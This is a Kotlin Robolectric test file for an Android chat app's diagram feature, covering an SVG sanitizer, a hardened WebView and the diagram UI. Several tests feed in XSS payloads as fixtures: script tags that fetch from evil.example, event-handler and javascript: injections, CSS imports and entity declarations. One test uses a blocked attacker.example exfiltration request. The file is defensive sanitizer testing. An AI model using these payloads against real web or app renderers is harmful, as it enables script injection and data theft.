package app.pixelmark.hylo.ui.chat

import android.content.ActivityNotFoundException
import android.content.ClipboardManager
import android.content.Context
import android.content.ContextWrapper
import android.content.Intent
import android.graphics.Bitmap
import android.net.Uri
import android.view.View
import android.view.ViewGroup
import android.webkit.RenderProcessGoneDetail
import android.webkit.WebResourceRequest
import android.webkit.WebSettings
import android.webkit.WebView
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.lazy.LazyColumn
import androidx.compose.foundation.lazy.itemsIndexed
import androidx.compose.runtime.CompositionLocalProvider
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableIntStateOf
import androidx.compose.runtime.setValue
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.asImageBitmap
import androidx.compose.ui.platform.LocalView
import androidx.compose.ui.test.assertHeightIsAtLeast
import androidx.compose.ui.test.assertIsDisplayed
import androidx.compose.ui.test.assertWidthIsAtLeast
import androidx.compose.ui.test.junit4.v2.createComposeRule
import androidx.compose.ui.test.onNodeWithTag
import androidx.compose.ui.test.onNodeWithText
import androidx.compose.ui.test.performClick
import androidx.compose.ui.unit.dp
import androidx.core.net.toUri
import androidx.test.core.app.ApplicationProvider
import app.pixelmark.hylo.core.designsystem.theme.HyloExpressiveTheme
import kotlinx.coroutines.runBlocking
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config
import java.io.ByteArrayOutputStream
import java.util.concurrent.atomic.AtomicInteger

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [34], qualifiers = "w390dp-h844dp")
class DiagramBlockCardTest {

    @get:Rule
    val composeTestRule = createComposeRule()

    private fun sampleRenderedDiagram(
        svg: String = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 120 60"><rect width="120" height="60"/></svg>""",
    ): RenderedDiagram {
        val bmp = Bitmap.createBitmap(120, 60, Bitmap.Config.ARGB_8888)
        val out = ByteArrayOutputStream()
        bmp.compress(Bitmap.CompressFormat.PNG, 100, out)
        return RenderedDiagram(
            sanitizedSvg = svg,
            pngBytes = out.toByteArray(),
            bitmap = bmp.asImageBitmap(),
            widthPx = bmp.width,
            heightPx = bmp.height,
        )
    }

    private class FakeDiagramRenderer(
        private val cache: DiagramRenderCache = DiagramRenderCache(),
        private val onRender: (DiagramLanguage, String, Int, Boolean, Boolean) -> DiagramRenderResult,
    ) : DiagramRenderer {
        val renderCalls = AtomicInteger(0)

        override fun getCached(key: DiagramCacheKey): RenderedDiagram? = cache.get(key)

        override suspend fun render(
            language: DiagramLanguage,
            source: String,
            viewportWidthPx: Int,
            isDarkTheme: Boolean,
            forceRefresh: Boolean,
        ): DiagramRenderResult {
            val key = DiagramCacheKey.create(language, source, viewportWidthPx, isDarkTheme)
            if (!forceRefresh) {
                cache.get(key)?.let { return DiagramRenderResult.Success(it) }
            }
            renderCalls.incrementAndGet()
            val result = onRender(language, source, viewportWidthPx, isDarkTheme, forceRefresh)
            if (result is DiagramRenderResult.Success) {
                cache.put(key, result.diagram)
            }
            return result
        }
    }

    private fun countWebViews(root: View?): Int {
        if (root == null) return 0
        var count = if (root is WebView) 1 else 0
        if (root is ViewGroup) {
            for (i in 0 until root.childCount) {
                count += countWebViews(root.getChildAt(i))
            }
        }
        return count
    }

    @Test
    fun diagramSvgSanitizer_stripsScriptsForeignObjectEventsAndExternalLinks() {
        val maliciousSvg = """
            <svg viewBox="0 0 200 100" onload="alert('xss')">
              <defs>
                <marker id="arrow"><path d="M0 0 L8 4 L0 8 z"/></marker>
              </defs>
              <style>
                @import url('https://evil.example/a.css');
                rect { fill: url(https://evil.example/bg.png); stroke: #8083ff; }
                line { marker-end: url(#arrow); }
              </style>
              <script>fetch('https://evil.example/steal')</script>
              <foreignObject x="0" y="0" width="100" height="50">
                <div xmlns="http://www.w3.org/1999/xhtml"><img src="https://evil.example/px.gif" onerror="alert(1)"/></div>
              </foreignObject>
              <a href="https://evil.example/phish" xlink:href="javascript:alert(2)" onclick="evil()">
                <rect x="10" y="10" width="80" height="40" onmouseover="alert(3)" />
              </a>
              <use href="#arrow" xlink:href="#arrow" />
              <line x1="0" y1="0" x2="50" y2="50" marker-end="url(#arrow)" />
              <text x="20" y="30">Gateway</text>
            </svg>
        """.trimIndent()

        val sanitized = DiagramSvgSanitizer.extractValidSvgOrNull(maliciousSvg)
        assertNotNull(sanitized)
        sanitized!!

        // Active / external attack vectors must be completely removed.
        assertFalse(sanitized.contains("<script", ignoreCase = true))
        assertFalse(sanitized.contains("fetch(", ignoreCase = true))
        assertFalse(sanitized.contains("<foreignObject", ignoreCase = true))
        assertFalse(sanitized.contains("onload=", ignoreCase = true))
        assertFalse(sanitized.contains("onclick=", ignoreCase = true))
        assertFalse(sanitized.contains("onmouseover=", ignoreCase = true))
        assertFalse(sanitized.contains("evil.example", ignoreCase = true))
        assertFalse(sanitized.contains("javascript:", ignoreCase = true))
        assertFalse(sanitized.contains("@import", ignoreCase = true))

        // Valid SVG geometry, xmlns, text, and internal #fragment references must survive.
        assertTrue(sanitized.contains("""xmlns="http://www.w3.org/2000/svg""""))
        assertTrue(sanitized.contains("Gateway"))
        assertTrue(sanitized.contains("""href="#arrow""""))
        assertTrue(sanitized.contains("""url(#arrow)"""))
    }

    @Test
    fun diagramSvgSanitizer_rejectsNestedTagAndAttributeReconstructionAndMalformedXml() {
        val nestedTagSvg = """<svg viewBox="0 0 100 100"><scr<meta>ipt>INERT_MARKER_TAG</scr<meta>ipt></svg>"""
        assertNull(DiagramSvgSanitizer.extractValidSvgOrNull(nestedTagSvg))
        assertEquals("", DiagramSvgSanitizer.sanitize(nestedTagSvg))

        val nestedAttrSvg = """<svg viewBox="0 0 100 100"><rect on onx="1"load="INERT_MARKER_ATTR" width="10" height="10"/></svg>"""
        assertNull(DiagramSvgSanitizer.extractValidSvgOrNull(nestedAttrSvg))
        assertEquals("", DiagramSvgSanitizer.sanitize(nestedAttrSvg))

        val unquotedAttrSvg = """<svg viewBox="0 0 100 100"><rect x="10" y="10" onmouseover=INERT_MARKER_UNQUOTED /></svg>"""
        assertNull(DiagramSvgSanitizer.extractValidSvgOrNull(unquotedAttrSvg))
    }

    @Test
    fun diagramSvgSanitizer_stripsDeeplyNestedScriptsAnimateSetAndNamespacePrefixedScripts() {
        val svg = """
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:svg="http://www.w3.org/2000/svg" viewBox="0 0 120 60">
              <g><g><g><g><script>INERT_MARKER_DEEP_G</script></g></g></g></g>
              <script><script><script><script>INERT_MARKER_DEEP_SCRIPT</script></script></script></script>
              <svg:script>INERT_MARKER_NS_SCRIPT</svg:script>
              <svg:rect x="5" y="5" width="40" height="20" fill="#336699">
                <animate attributeName="x" from="5" to="50" dur="1s"/>
                <set attributeName="href" to="INERT_MARKER_SET"/>
              </svg:rect>
              <handler>INERT_MARKER_HANDLER</handler>
              <text x="10" y="40">SafeNode</text>
            </svg>
        """.trimIndent()

        val sanitized = DiagramSvgSanitizer.extractValidSvgOrNull(svg)
        assertNotNull(sanitized)
        sanitized!!

        assertFalse(sanitized.contains("script", ignoreCase = true))
        assertFalse(sanitized.contains("INERT_MARKER_DEEP_G"))
        assertFalse(sanitized.contains("INERT_MARKER_DEEP_SCRIPT"))
        assertFalse(sanitized.contains("INERT_MARKER_NS_SCRIPT"))
        assertFalse(sanitized.contains("<animate", ignoreCase = true))
        assertFalse(sanitized.contains("<set", ignoreCase = true))
        assertFalse(sanitized.contains("INERT_MARKER_SET"))
        assertFalse(sanitized.contains("<handler", ignoreCase = true))
        assertFalse(sanitized.contains("INERT_MARKER_HANDLER"))

        assertTrue(sanitized.contains("<rect"))
        assertTrue(sanitized.contains("SafeNode"))
    }

    @Test
    fun diagramSvgSanitizer_rejectsDoctypeAndEntityDeclarations() {
        val doctypeWithEntity = """
            <!DOCTYPE svg [
              <!ENTITY marker "INERT_MARKER_ENTITY">
            ]>
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 50">
              <text x="10" y="25">&marker;</text>
            </svg>
        """.trimIndent()
        assertNull(DiagramSvgSanitizer.extractValidSvgOrNull(doctypeWithEntity))

        val externalDoctype = """
            <!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 50">
              <rect width="100" height="50"/>
            </svg>
        """.trimIndent()
        assertNull(DiagramSvgSanitizer.extractValidSvgOrNull(externalDoctype))
    }

    @Test
    fun diagramSvgSanitizer_preservesValidMermaidAndSvgDiagramsAndSanitizesCssFixedPoint() {
        val mermaidStyleSvg = """
            <svg id="mermaid-1" viewBox="0 0 320 120" role="graphics-document document">
              <style>
                @imp@import url('https://evil.example/inner.css');ort url('https://evil.example/outer.css');
                .node rect { fill: exp/**/ression(INERT_MARKER_CSS); stroke: #8083ff; }
                .edge path { marker-end: url("#arrow-head"); }
              </style>
              <defs>
                <marker id="arrow-head" markerWidth="10" markerHeight="10" refX="8" refY="5" orient="auto">
                  <path d="M0,0 L10,5 L0,10 Z" fill="#8083ff"/>
                </marker>
                <linearGradient id="bgGrad" x1="0%" y1="0%" x2="100%" y2="0%">
                  <stop offset="0%" stop-color="#111827"/>
                  <stop offset="100%" stop-color="#1f2937"/>
                </linearGradient>
              </defs>
              <g class="nodes">
                <rect x="10" y="20" width="100" height="44" rx="8" fill="url(#bgGrad)" style="stroke: #8083ff; background: url(https://evil.example/bg.png)"/>
                <text x="60" y="46" text-anchor="middle"><tspan>Mobile App</tspan></text>
              </g>
              <g class="edge">
                <path d="M110,42 L210,42" stroke="#8083ff" stroke-width="2" marker-end="url(#arrow-head)"/>
              </g>
            </svg>
        """.trimIndent()

        val sanitized = DiagramSvgSanitizer.extractValidSvgOrNull(mermaidStyleSvg)
        assertNotNull(sanitized)
        sanitized!!

        assertFalse(sanitized.contains("@import", ignoreCase = true))
        assertFalse(sanitized.contains("evil.example", ignoreCase = true))
        assertFalse(sanitized.contains("expression", ignoreCase = true))
        assertFalse(sanitized.contains("INERT_MARKER_CSS"))

        assertTrue(sanitized.contains("""xmlns="http://www.w3.org/2000/svg""""))
        assertTrue(sanitized.contains("""viewBox="0 0 320 120""""))
        assertTrue(sanitized.contains("<linearGradient"))
        assertTrue(sanitized.contains("url(#bgGrad)"))
        assertTrue(sanitized.contains("url(#arrow-head)"))
        assertTrue(sanitized.contains("<tspan>Mobile App</tspan>"))
    }

    @Test
    fun diagramSvgSanitizer_rejectsNonSvgMarkup() {
        assertNull(DiagramSvgSanitizer.extractValidSvgOrNull("<html><body>hello</body></html>"))
        assertNull(DiagramSvgSanitizer.extractValidSvgOrNull("   "))
    }

    @Test
    fun diagramWebViewHardening_blocksAllRequestsWithHttp403AndHardensSettings() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val webView = WebView(context)
        DiagramWebViewHardening.configureSandboxedDiagramWebView(webView)

        assertTrue(webView.settings.javaScriptEnabled)
        assertFalse(webView.settings.allowFileAccess)
        assertFalse(webView.settings.allowContentAccess)
        assertFalse(webView.settings.domStorageEnabled)
        assertTrue(webView.settings.blockNetworkLoads)
        assertTrue(webView.settings.blockNetworkImage)
        assertEquals(WebSettings.LOAD_NO_CACHE, webView.settings.cacheMode)
        assertEquals(WebSettings.MIXED_CONTENT_NEVER_ALLOW, webView.settings.mixedContentMode)

        val client = DiagramWebViewHardening.createHardenedWebViewClient()
        val externalRequest = object : WebResourceRequest {
            override fun getUrl(): Uri = "https://attacker.example/exfil.js".toUri()
            override fun isForMainFrame(): Boolean = false
            override fun isRedirect(): Boolean = false
            override fun hasGesture(): Boolean = false
            override fun getMethod(): String = "GET"
            override fun getRequestHeaders(): MutableMap<String, String> = mutableMapOf()
        }
        val response = client.shouldInterceptRequest(webView, externalRequest)
        assertNotNull(response)
        assertEquals(403, response!!.statusCode)
        assertEquals("Blocked", response.reasonPhrase)
        assertEquals(0, response.data.readBytes().size)
        assertTrue(client.shouldOverrideUrlLoading(webView, externalRequest))

        // Main-frame loadDataWithBaseURL data:text/html and sanitized data:image/svg+xml rasterization pass through.
        val mainFrameDataReq = object : WebResourceRequest {
            override fun getUrl(): Uri = "data:text/html;charset=utf-8;base64,".toUri()
            override fun isForMainFrame(): Boolean = true
            override fun isRedirect(): Boolean = false
            override fun hasGesture(): Boolean = false
            override fun getMethod(): String = "GET"
            override fun getRequestHeaders(): MutableMap<String, String> = mutableMapOf()
        }
        assertNull(client.shouldInterceptRequest(webView, mainFrameDataReq))
        val svgRasterReq = object : WebResourceRequest {
            override fun getUrl(): Uri = "data:image/svg+xml;base64,PHN2Zy8+".toUri()
            override fun isForMainFrame(): Boolean = false
            override fun isRedirect(): Boolean = false
            override fun hasGesture(): Boolean = false
            override fun getMethod(): String = "GET"
            override fun getRequestHeaders(): MutableMap<String, String> = mutableMapOf()
        }
        assertNull(client.shouldInterceptRequest(webView, svgRasterReq))

        // Verify bundled offline mermaid.min.js asset exists and shell uses strict securityLevel + CSP.
        val assetStream = context.assets.open(HeadlessWebViewDiagramRenderer.MERMAID_ASSET_PATH)
        val assetHeader = assetStream.bufferedReader().use { it.readLine().orEmpty() }
        assertTrue(assetHeader.isNotBlank())

        val shell = HeadlessWebViewDiagramRenderer.buildRendererHtmlShell("//stub")
        assertTrue(shell.contains("securityLevel: 'strict'"))
        assertTrue(shell.contains("htmlLabels: false"))
        assertTrue(shell.contains("default-src 'none'"))
        assertTrue(shell.contains("connect-src 'none'"))
        assertTrue(shell.contains("ctx.fillStyle = isDark ? '${HeadlessWebViewDiagramRenderer.DARK_PNG_BACKDROP}' : '${HeadlessWebViewDiagramRenderer.LIGHT_PNG_BACKDROP}'"))
        assertTrue(shell.contains("ctx.fillRect(0, 0, outW, outH)"))
        assertTrue(shell.indexOf("ctx.fillRect(0, 0, outW, outH)") < shell.indexOf("canvas.toDataURL('image/png')"))
    }

    @Test
    fun diagramWebViewHardening_handlesRenderProcessGoneAndTriggersRecovery() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val webView = WebView(context)
        var recoveredView: WebView? = null
        val client = DiagramWebViewHardening.createHardenedWebViewClient(
            onRenderProcessGone = { view, _ -> recoveredView = view },
        )
        val detail = object : RenderProcessGoneDetail() {
            override fun didCrash(): Boolean = true
            override fun rendererPriorityAtExit(): Int = 0
        }

        val handled = client.onRenderProcessGone(webView, detail)
        assertTrue("onRenderProcessGone must return true to prevent app termination", handled)
        assertEquals(webView, recoveredView)
    }

    @Test
    fun headlessDiagramRenderer_handleRenderProcessGoneFailsPendingCallbacksImmediately() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val renderer = HeadlessWebViewDiagramRenderer(context)
        var completedOk: Boolean? = null
        var completedPayload: String? = null
        renderer.registerPendingCallbackForTest(42L) { ok, payload ->
            completedOk = ok
            completedPayload = payload
        }
        assertEquals(1, renderer.pendingCallbackCountForTest())

        renderer.handleRenderProcessGone(deadView = null)

        assertEquals(0, renderer.pendingCallbackCountForTest())
        assertFalse(renderer.hasActiveWebViewForTest())
        assertEquals(false, completedOk)
        assertEquals(HeadlessWebViewDiagramRenderer.RENDER_PROCESS_GONE_MESSAGE, completedPayload)
    }

    @Test
    fun gatewayMediaLoader_stillRejectsInlineSvgDataUrls() {
        assertNull(
            AuthenticatedGatewayMediaLoader.parseImageDataUrlHeader(
                "data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=",
            ),
        )
        assertNotNull(
            AuthenticatedGatewayMediaLoader.parseImageDataUrlHeader(
                "data:image/png;base64,iVBORw0KGgo=",
            ),
        )
    }

    @Test
    fun parseMarkdownBlocks_dispatchesClosedMermaidAndSvgToDiagramBlockAndKeepsUnclosedAsCodeBlock() {
        val closedMarkdown = """
            Here is the pipeline:

            ```mermaid
            flowchart TD
              A[Mobile App] --> B[Gateway]
            ```

            ```svg
            <svg viewBox="0 0 10 10"><circle cx="5" cy="5" r="4"/></svg>
            ```

            ```kotlin
            fun hello() = Unit
            ```
        """.trimIndent()

        val closedBlocks = parseMarkdownBlocks(closedMarkdown)
        val diagramBlocks = closedBlocks.filterIsInstance<MdBlockNode.DiagramBlock>()
        val codeBlocks = closedBlocks.filterIsInstance<MdBlockNode.CodeBlock>()
        assertEquals(2, diagramBlocks.size)
        assertEquals(DiagramLanguage.MERMAID, diagramBlocks[0].language)
        assertEquals(DiagramLanguage.SVG, diagramBlocks[1].language)
        assertEquals(1, codeBlocks.size)
        assertEquals("kotlin", codeBlocks[0].language)

        // While streaming (no closing fence yet), mermaid must stay CodeBlock.
        val streamingMarkdown = "```mermaid\nflowchart TD\n  A --> B"
        val streamingBlocks = parseMarkdownBlocks(streamingMarkdown)
        assertTrue(streamingBlocks.none { it is MdBlockNode.DiagramBlock })
        val streamingCode = streamingBlocks.filterIsInstance<MdBlockNode.CodeBlock>().single()
        assertEquals("mermaid", streamingCode.language)
    }

    @Test
    fun diagramCacheKey_normalizesSourceAndIsolatesThemeLanguageAndWidth() {
        val k1 = DiagramCacheKey.create(DiagramLanguage.MERMAID, "graph TD\r\nA-->B  ", 360, isDarkTheme = true)
        val k2 = DiagramCacheKey.create(DiagramLanguage.MERMAID, "graph TD\nA-->B", 365, isDarkTheme = true)
        val kLight = DiagramCacheKey.create(DiagramLanguage.MERMAID, "graph TD\nA-->B", 360, isDarkTheme = false)
        val kSvg = DiagramCacheKey.create(DiagramLanguage.SVG, "graph TD\nA-->B", 360, isDarkTheme = true)
        val kWide = DiagramCacheKey.create(DiagramLanguage.MERMAID, "graph TD\nA-->B", 900, isDarkTheme = true)

        assertEquals(k1, k2)
        assertNotEquals(k1, kLight)
        assertNotEquals(k1, kSvg)
        assertNotEquals(k1, kWide)
    }

    @Test
    fun diagramBlockCard_lazyColumnWithFiveDiagramsMountsZeroWebViewsAndReusesCacheOnRecomposition() {
        val rendered = sampleRenderedDiagram()
        val fakeRenderer = FakeDiagramRenderer { _, _, _, _, _ ->
            DiagramRenderResult.Success(rendered)
        }
        val messages = (1..5).map { idx ->
            """
            ```mermaid
            flowchart TD
              A$idx[Client $idx] --> B$idx[Gateway $idx]
            ```
            """.trimIndent()
        }
        var recomposeTick by mutableIntStateOf(0)
        var rootView: View? = null

        composeTestRule.setContent {
            rootView = LocalView.current.rootView
            HyloExpressiveTheme(darkTheme = true) {
                CompositionLocalProvider(LocalDiagramRenderer provides fakeRenderer) {
                    // Read state to trigger recomposition later.
                    val tick = recomposeTick
                    LazyColumn(modifier = Modifier.fillMaxSize()) {
                        itemsIndexed(messages) { idx, md ->
                            MarkdownContent(
                                markdown = md,
                                keyPrefix = "msg_${idx}_$tick",
                            )
                        }
                    }
                }
            }
        }

        composeTestRule.waitForIdle()
        assertEquals("Chat LazyColumn must mount zero WebViews", 0, countWebViews(rootView))
        val initialCalls = fakeRenderer.renderCalls.get()
        assertTrue("Expected at least one diagram render", initialCalls > 0)

        // Trigger recomposition with new keyPrefix; cache keys match so render() must NOT re-run.
        recomposeTick++
        composeTestRule.waitForIdle()
        assertEquals("Recomposition should reuse cached bitmaps", initialCalls, fakeRenderer.renderCalls.get())
        assertEquals(0, countWebViews(rootView))
    }

    @Test
    fun diagramBlockCard_togglesCodeViewCopiesSourceAndOpensFullscreenLightbox() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val rendered = sampleRenderedDiagram()
        val fakeRenderer = FakeDiagramRenderer { _, _, _, _, _ ->
            DiagramRenderResult.Success(rendered)
        }
        val source = "flowchart TD\n  A[Mobile App] --> B[Gateway]"
        val markdown = "```mermaid\n$source\n```"

        composeTestRule.setContent {
            HyloExpressiveTheme(darkTheme = true) {
                CompositionLocalProvider(LocalDiagramRenderer provides fakeRenderer) {
                    MarkdownContent(markdown = markdown, keyPrefix = "diag")
                }
            }
        }

        composeTestRule.waitForIdle()
        val blockKey = "diag_0"
        composeTestRule.onNodeWithTag("${DiagramCardTestTags.CARD_PREFIX}$blockKey").assertIsDisplayed()
        composeTestRule.onNodeWithTag("${DiagramCardTestTags.PREVIEW_IMAGE_PREFIX}$blockKey").assertIsDisplayed()
        composeTestRule.onNodeWithText("Tap to zoom").assertIsDisplayed()

        // Toggle tabs meet >= 48dp minimum touch targets
        composeTestRule
            .onNodeWithTag("${DiagramCardTestTags.TAB_DIAGRAM_PREFIX}$blockKey")
            .assertWidthIsAtLeast(48.dp)
            .assertHeightIsAtLeast(48.dp)
        composeTestRule
            .onNodeWithTag("${DiagramCardTestTags.TAB_CODE_PREFIX}$blockKey")
            .assertWidthIsAtLeast(48.dp)
            .assertHeightIsAtLeast(48.dp)

        // Toggle to Code view and back to Diagram view.
        composeTestRule.onNodeWithTag("${DiagramCardTestTags.TAB_CODE_PREFIX}$blockKey").performClick()
        composeTestRule.waitForIdle()
        composeTestRule.onNodeWithTag("${DiagramCardTestTags.CODE_VIEW_PREFIX}$blockKey").assertIsDisplayed()

        composeTestRule.onNodeWithTag("${DiagramCardTestTags.TAB_DIAGRAM_PREFIX}$blockKey").performClick()
        composeTestRule.waitForIdle()
        composeTestRule.onNodeWithTag("${DiagramCardTestTags.PREVIEW_IMAGE_PREFIX}$blockKey").assertIsDisplayed()

        // Copy source to clipboard.
        composeTestRule.onNodeWithTag("${DiagramCardTestTags.COPY_PREFIX}$blockKey").performClick()
        composeTestRule.waitForIdle()
        val clipboard = context.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
        assertEquals(source, clipboard.primaryClip?.getItemAt(0)?.text?.toString())

        // Open fullscreen lightbox via Expand button and verify controls and 48dp touch targets.
        composeTestRule.onNodeWithTag("${DiagramCardTestTags.EXPAND_PREFIX}$blockKey").performClick()
        composeTestRule.waitForIdle()
        composeTestRule.onNodeWithTag(DiagramCardTestTags.LIGHTBOX).assertIsDisplayed()
        composeTestRule
            .onNodeWithTag(DiagramCardTestTags.LIGHTBOX_RESET)
            .assertIsDisplayed()
            .assertWidthIsAtLeast(48.dp)
            .assertHeightIsAtLeast(48.dp)
        composeTestRule
            .onNodeWithTag(DiagramCardTestTags.LIGHTBOX_SAVE_PNG)
            .assertIsDisplayed()
            .assertWidthIsAtLeast(48.dp)
            .assertHeightIsAtLeast(48.dp)
        composeTestRule
            .onNodeWithTag(DiagramCardTestTags.LIGHTBOX_SHARE_PNG)
            .assertIsDisplayed()
            .assertWidthIsAtLeast(48.dp)
            .assertHeightIsAtLeast(48.dp)
        composeTestRule
            .onNodeWithTag(DiagramCardTestTags.LIGHTBOX_SHARE_SVG)
            .assertIsDisplayed()
            .assertWidthIsAtLeast(48.dp)
            .assertHeightIsAtLeast(48.dp)

        composeTestRule
            .onNodeWithTag(DiagramCardTestTags.LIGHTBOX_CLOSE)
            .assertWidthIsAtLeast(48.dp)
            .assertHeightIsAtLeast(48.dp)
            .performClick()
        composeTestRule.waitForIdle()
    }

    @Test
    fun diagramBlockCard_malformedSyntaxShowsErrorBannerWithRetryAndCodeFallback() {
        var shouldFail = true
        val rendered = sampleRenderedDiagram()
        val fakeRenderer = FakeDiagramRenderer { _, _, _, _, _ ->
            if (shouldFail) {
                DiagramRenderResult.Error("Syntax error in mermaid graph")
            } else {
                DiagramRenderResult.Success(rendered)
            }
        }
        val markdown = "```mermaid\nflowchart TD\n  A ---> ???\n```"

        composeTestRule.setContent {
            HyloExpressiveTheme(darkTheme = true) {
                CompositionLocalProvider(LocalDiagramRenderer provides fakeRenderer) {
                    MarkdownContent(markdown = markdown, keyPrefix = "err")
                }
            }
        }

        composeTestRule.waitForIdle()
        val blockKey = "err_0"
        composeTestRule.onNodeWithTag("${DiagramCardTestTags.ERROR_BANNER_PREFIX}$blockKey").assertIsDisplayed()
        composeTestRule.onNodeWithText("Syntax error in mermaid graph").assertIsDisplayed()
        // Raw code remains visible and readable in error fallback.
        composeTestRule.onNodeWithTag("${DiagramCardTestTags.CODE_VIEW_PREFIX}$blockKey").assertIsDisplayed()

        // Retry after fixing condition transitions to rendered diagram preview.
        shouldFail = false
        composeTestRule.onNodeWithTag("${DiagramCardTestTags.RETRY_PREFIX}$blockKey").performClick()
        composeTestRule.waitForIdle()
        composeTestRule.onNodeWithTag("${DiagramCardTestTags.PREVIEW_IMAGE_PREFIX}$blockKey").assertIsDisplayed()
    }

    @Test
    fun diagramExportHelpers_writePngAndSvgFilesWithFileProviderUris() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val rendered = sampleRenderedDiagram()

        val pngUri = saveDiagramPngToShareCache(context, rendered.pngBytes, "pipeline")
        val svgUri = saveDiagramSvgToShareCache(context, rendered.sanitizedSvg, "pipeline")

        assertNotNull(pngUri)
        assertNotNull(svgUri)
        assertEquals("content", pngUri!!.scheme)
        assertEquals("content", svgUri!!.scheme)
        assertTrue(pngUri.toString().endsWith(".png"))
        assertTrue(svgUri.toString().endsWith(".svg"))
    }

    @Test
    fun diagramExportAndShareHelpers_returnFailuresAndShowErrorToasts() = runBlocking {
        val baseContext = ApplicationProvider.getApplicationContext<Context>()
        val throwingContext = object : ContextWrapper(baseContext) {
            override fun startActivity(intent: Intent?) {
                throw ActivityNotFoundException("No share target")
            }
        }
        val rendered = sampleRenderedDiagram()
        val dummyUri = "content://app.pixelmark.hylo.fileprovider/shared/diagram.png".toUri()

        assertFalse(shareDiagramFile(throwingContext, dummyUri, "image/png", "Share diagram PNG"))

        val toasts = mutableListOf<String>()
        val galleryFail = exportDiagramPngToGallery(
            context = baseContext,
            pngBytes = rendered.pngBytes,
            suggestedName = "flow",
            saveToGallery = { _, _, _ -> false },
            showToast = { _, msg -> toasts += msg },
        )
        assertTrue(galleryFail is DiagramExportResult.Failure)

        val pngCacheFail = exportAndShareDiagramPng(
            context = baseContext,
            pngBytes = rendered.pngBytes,
            suggestedName = "flow",
            writeShareCache = { _, _, _ -> null },
            showToast = { _, msg -> toasts += msg },
        )
        assertTrue(pngCacheFail is DiagramExportResult.Failure)

        val pngShareFail = exportAndShareDiagramPng(
            context = throwingContext,
            pngBytes = rendered.pngBytes,
            suggestedName = "flow",
            writeShareCache = { _, _, _ -> dummyUri },
            showToast = { _, msg -> toasts += msg },
        )
        assertTrue(pngShareFail is DiagramExportResult.Failure)

        val svgCacheFail = exportAndShareDiagramSvg(
            context = baseContext,
            sanitizedSvg = rendered.sanitizedSvg,
            suggestedName = "flow",
            writeShareCache = { _, _, _ -> null },
            showToast = { _, msg -> toasts += msg },
        )
        assertTrue(svgCacheFail is DiagramExportResult.Failure)

        val svgShareFail = exportAndShareDiagramSvg(
            context = throwingContext,
            sanitizedSvg = rendered.sanitizedSvg,
            suggestedName = "flow",
            writeShareCache = { _, _, _ -> dummyUri },
            showToast = { _, msg -> toasts += msg },
        )
        assertTrue(svgShareFail is DiagramExportResult.Failure)

        assertEquals(
            listOf(
                "Couldn't save PNG to Photos",
                "Couldn't prepare PNG for sharing",
                "No app available to share diagram",
                "Couldn't prepare SVG for sharing",
                "No app available to share diagram",
            ),
            toasts,
        )
    }

    @Test
    fun diagramLightboxDialog_rendersInLightThemeWithAllControlsDisplayed() {
        val rendered = sampleRenderedDiagram()
        composeTestRule.setContent {
            HyloExpressiveTheme(darkTheme = false) {
                DiagramLightboxDialog(
                    diagram = rendered,
                    title = "mermaid",
                    onDismiss = {},
                )
            }
        }

        composeTestRule.waitForIdle()
        composeTestRule.onNodeWithTag(DiagramCardTestTags.LIGHTBOX).assertIsDisplayed()
        composeTestRule.onNodeWithTag(DiagramCardTestTags.LIGHTBOX_RESET).assertIsDisplayed()
        composeTestRule.onNodeWithTag(DiagramCardTestTags.LIGHTBOX_CLOSE).assertIsDisplayed()
        composeTestRule.onNodeWithTag(DiagramCardTestTags.LIGHTBOX_SAVE_PNG).assertIsDisplayed()
        composeTestRule.onNodeWithTag(DiagramCardTestTags.LIGHTBOX_SHARE_PNG).assertIsDisplayed()
        composeTestRule.onNodeWithTag(DiagramCardTestTags.LIGHTBOX_SHARE_SVG).assertIsDisplayed()
    }
}
